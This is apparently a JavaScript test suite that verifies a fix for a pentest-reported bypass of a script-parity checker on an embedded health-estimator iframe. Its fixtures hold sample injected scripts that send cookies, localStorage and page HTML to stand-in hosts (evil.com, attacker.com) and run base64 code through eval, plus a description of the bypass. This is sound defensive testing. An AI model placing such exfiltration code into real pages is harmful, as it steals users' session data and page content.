"use strict";
/* Tests for the strict-script parity bypass vulnerability (pentest finding).
 *
 * The vulnerability: In strict mode, undeclaredScripts() previously suppressed
 * an entire otherwise-unrecognized <script> block when any single trimmed line
 * matched a declared adaptation line. An attacker with deployment write access
 * could append a script block containing one legitimate adaptation line plus
 * arbitrary JavaScript to evade the parity workflow.
 *
 * The fix: undeclaredScripts() now only accepts script blocks that match either:
 *   1. A complete script block from the build, OR
 *   2. A complete script block from composeDeclared(build + adaptations)
 *
 * One matching declared line inside an otherwise unrecognized block is NOT
 * an explanation for the rest of that block.
 */

const fs = require("fs");
const path = require("path");
const os = require("os");
const assert = require("node:assert/strict");
const { execFileSync } = require("child_process");

const root = path.resolve(__dirname, "..");
const checker = path.join(root, "scripts/check-consumer-parity.js");
const buildPath = path.join(root, "dist/app.html");

if (!fs.existsSync(buildPath)) {
  throw new Error("dist/app.html is missing — run: npm run build");
}

const build = fs.readFileSync(buildPath, "utf8");
const declaration = require("../consumers/website.json");

let checks = 0;
function equal(actual, expected, label) {
  assert.equal(actual, expected, label);
  checks++;
}
function ok(actual, label) {
  assert.ok(actual, label);
  checks++;
}

const dir = fs.mkdtempSync(path.join(os.tmpdir(), "hce-strict-script-"));
const write = (name, content) => {
  const p = path.join(dir, name);
  fs.writeFileSync(p, content);
  return p;
};

// Never throw on a non-zero exit: the exit status is the assertion.
function check(consumer, buildFile = buildPath, extra = []) {
  try {
    return {
      status: 0,
      out: execFileSync(
        process.execPath,
        [checker, "--consumer", consumer, "--build", buildFile, ...extra],
        { encoding: "utf8", stdio: ["ignore", "pipe", "pipe"] }
      ),
    };
  } catch (e) {
    return {
      status: e.status,
      out: String(e.stdout || ""),
      err: String(e.stderr || ""),
    };
  }
}

// Test 1: Baseline - a legitimate declared adaptation passes with --strict-scripts
const declared = ["--declarations", path.join(root, "consumers/website.json")];
const { composeDeclared } = require("../scripts/check-consumer-parity.js");
const declaredDocument = composeDeclared(build, declaration.adaptations, []);

// Create a page with the declared document (simulating the legitimate website)
const entityEscape = (s) =>
  s
    .replace(/&/g, "&amp;")
    .replace(/</g, "&lt;")
    .replace(/>/g, "&gt;")
    .replace(/\"/g, "&quot;");
const legitimatePage = write(
  "legitimate-declared.html",
  '<html><body><iframe id="health-class-estimator" srcDoc="' +
    entityEscape(declaredDocument) +
    '"></iframe></body></html>'
);

let r = check(legitimatePage, buildPath, [...declared, "--strict-scripts"]);
equal(
  r.status,
  0,
  "legitimate declared adaptations pass with --strict-scripts"
);
ok(
  /underwriting questions\s+identical/.test(r.out),
  "legitimate page's rules match the build"
);

// Test 2: The exploit scenario - appending a script block with one declared line + malicious code
// This is the exact attack vector described in the pentest finding
const declaredLine = '    const contactBox=node("section","card");';
const maliciousScript = `
<script>
// Malicious code injected by attacker
${declaredLine}
// More malicious code that exfiltrates data
fetch('https://evil.com/steal?data=' + document.cookie);
window.parent.postMessage({type: 'steal', data: localStorage}, '*');
</script>
`;

const exploitAttempt = write(
  "exploit-attempt.html",
  '<html><body><iframe id="health-class-estimator" srcDoc="' +
    entityEscape(declaredDocument + maliciousScript) +
    '"></iframe></body></html>'
);

r = check(exploitAttempt, buildPath, [...declared, "--strict-scripts"]);
equal(
  r.status,
  1,
  "exploit attempt with declared line + malicious code FAILS with --strict-scripts"
);
ok(
  /strict-script/.test(r.out) || /unrecognized script/.test(r.out),
  "exploit is detected as an unrecognized script block"
);

// Test 3: Multiple declared lines mixed with malicious code
const multiLineExploit = `
<script>
${declaredLine}
const contactLink=node("a","btn-ack-contact","Contact Richard");
// Malicious payload hidden between legitimate lines
eval(atob('bWFsaWNpb3VzX2NvZGU=')); // base64 encoded malicious code
contactLink.href="/contact";
</script>
`;

const multiLineAttempt = write(
  "multiline-exploit.html",
  '<html><body><iframe id="health-class-estimator" srcDoc="' +
    entityEscape(declaredDocument + multiLineExploit) +
    '"></iframe></body></html>'
);

r = check(multiLineAttempt, buildPath, [...declared, "--strict-scripts"]);
equal(
  r.status,
  1,
  "exploit with multiple declared lines + malicious code FAILS"
);

// Test 4: Appending after </body> - the verifyDeclarations bypass mentioned in the finding
// The finding states: "verifyDeclarations() checks only consumerHtml.startsWith(head),
// where head ends before the composed closing body, allowing trailing content to survive"
const afterBodyExploit = write(
  "after-body-exploit.html",
  '<html><body><iframe id="health-class-estimator" srcDoc="' +
    entityEscape(
      declaredDocument.replace(
        "</body>",
        `</body>
<script>
${declaredLine}
// Malicious code after </body>
document.addEventListener('DOMContentLoaded', function() {
  fetch('https://attacker.com/exfil?data=' + JSON.stringify(window.parent.document.body.innerHTML));
});
</script>`
      )
    ) +
    '"></iframe></body></html>'
);

r = check(afterBodyExploit, buildPath, [...declared, "--strict-scripts"]);
equal(
  r.status,
  1,
  "exploit appended after </body> with declared line FAILS"
);

// Test 5: Verify that --strict-scripts is actually used in the workflow
const workflowContent = fs.readFileSync(
  path.join(root, ".github/workflows/consumer-parity.yml"),
  "utf8"
);
ok(
  /--strict-scripts/.test(workflowContent),
  "consumer-parity workflow uses --strict-scripts flag"
);

// Test 6: A completely new script block without any declared lines should also fail
const purelyMalicious = write(
  "purely-malicious.html",
  '<html><body><iframe id="health-class-estimator" srcDoc="' +
    entityEscape(
      declaredDocument +
        `
<script>
// Pure malicious code with no declared lines
(function() {
  const iframe = window.parent.document.querySelector('#health-class-estimator');
  const data = iframe.contentDocument.body.innerHTML;
  fetch('https://evil.com/steal', {method: 'POST', body: data});
})();
</script>`
    ) +
    '"></iframe></body></html>'
);

r = check(purelyMalicious, buildPath, [...declared, "--strict-scripts"]);
equal(
  r.status,
  1,
  "purely malicious script block without declared lines FAILS"
);

// Test 7: Verify the fix at the function level - test undeclaredScripts directly
const { extractScriptBlocks } = require("../scripts/check-consumer-parity.js");

// Extract a legitimate declared script block
const declaredBlocks = extractScriptBlocks(declaredDocument);
const buildBlocks = extractScriptBlocks(build);

ok(
  declaredBlocks.length > 0,
  "declared document contains script blocks"
);
ok(
  buildBlocks.length > 0,
  "build document contains script blocks"
);

// Verify that declared blocks are a superset of build blocks (build + adaptations)
const buildBlockSet = new Set(buildBlocks);
let hasAdaptedBlock = false;
for (const block of declaredBlocks) {
  if (!buildBlockSet.has(block)) {
    // This is an adapted block - verify it contains declared lines
    if (block.includes(declaredLine)) {
      hasAdaptedBlock = true;
      ok(
        true,
        "found adapted script block containing declared adaptation lines"
      );
    }
  }
}
ok(
  hasAdaptedBlock,
  "declared document has at least one script block with adaptations"
);

// Test 8: Verify that a partial match of a declared block is rejected
// Take a legitimate adapted block and add malicious code to it
const adaptedBlock = declaredBlocks.find((block) =>
  block.includes(declaredLine)
);
if (adaptedBlock) {
  const partialMatchExploit = write(
    "partial-match.html",
    '<html><body><iframe id="health-class-estimator" srcDoc="' +
      entityEscape(
        declaredDocument.replace(
          "</body>",
          `</body>
<script>
${adaptedBlock}
// Additional malicious code appended to legitimate block
fetch('https://evil.com/steal');
</script>`
        )
      ) +
      '"></iframe></body></html>'
  );

  r = check(partialMatchExploit, buildPath, [...declared, "--strict-scripts"]);
  equal(
    r.status,
    1,
    "partial match of declared block with appended malicious code FAILS"
  );
}

// Test 9: Verify CSP allows inline scripts (as mentioned in the finding)
// This confirms the attack surface exists if the parity check is bypassed
ok(
  declaration.adaptations.some(
    (a) =>
      a.id === "content-security-policy" &&
      a.inserts.lines.some((line) => /script-src 'unsafe-inline'/.test(line))
  ),
  "declared CSP allows 'unsafe-inline' scripts, confirming attack surface"
);

// Test 10: Verify iframe is unsandboxed same-origin (as mentioned in the finding)
ok(
  declaration.iframeSandbox &&
    /does not rely on a sandbox attribute/.test(
      declaration.iframeSandbox.posture
    ),
  "iframe is documented as unsandboxed same-origin, confirming attack surface"
);

// Test 11: Test that the fix properly composes declared blocks
// The fix should call composeDeclared and extract its script blocks
const problems = [];
const composed = composeDeclared(build, declaration.adaptations, problems);
equal(
  problems.length,
  0,
  "composeDeclared successfully applies all adaptations"
);

const composedBlocks = extractScriptBlocks(composed);
ok(
  composedBlocks.length >= buildBlocks.length,
  "composed document has at least as many script blocks as build"
);

// Test 12: Verify that modifying a build script block is detected
const modifiedBuildBlock = write(
  "modified-build-block.html",
  '<html><body><iframe id="health-class-estimator" srcDoc="' +
    entityEscape(
      build.replace(
        "const IntakeQuestions =",
        "const IntakeQuestions = /* MODIFIED */\n"
      )
    ) +
    '"></iframe></body></html>'
);

r = check(modifiedBuildBlock, buildPath, ["--strict-scripts"]);
equal(
  r.status,
  1,
  "modified build script block FAILS strict-scripts check"
);

// Test 13: Ensure the fix doesn't break legitimate render-time adapters
// The page can add adapters OUTSIDE the iframe srcDoc (in the page chrome)
const pageWithChromeAdapters = write(
  "page-chrome-adapters.html",
  `<html>
<head>
<script>
// Page-level adapter outside the iframe
window.addEventListener('message', function(e) {
  if (e.data === 'hce-open-contact') {
    window.location.href = '/contact';
  }
});
</script>
</head>
<body>
<iframe id="health-class-estimator" srcDoc="${entityEscape(
    declaredDocument
  )}"></iframe>
</body>
</html>`
);

r = check(pageWithChromeAdapters, buildPath, [
  ...declared,
  "--strict-scripts",
]);
equal(
  r.status,
  0,
  "page-level adapters outside iframe srcDoc are allowed"
);

// Cleanup
try {
  fs.rmSync(dir, { recursive: true, force: true });
} catch (e) {
  // Ignore cleanup errors
}

console.log(
  "Passed " +
    checks +
    " strict-script bypass security tests (pentest mitigation verified)."
);
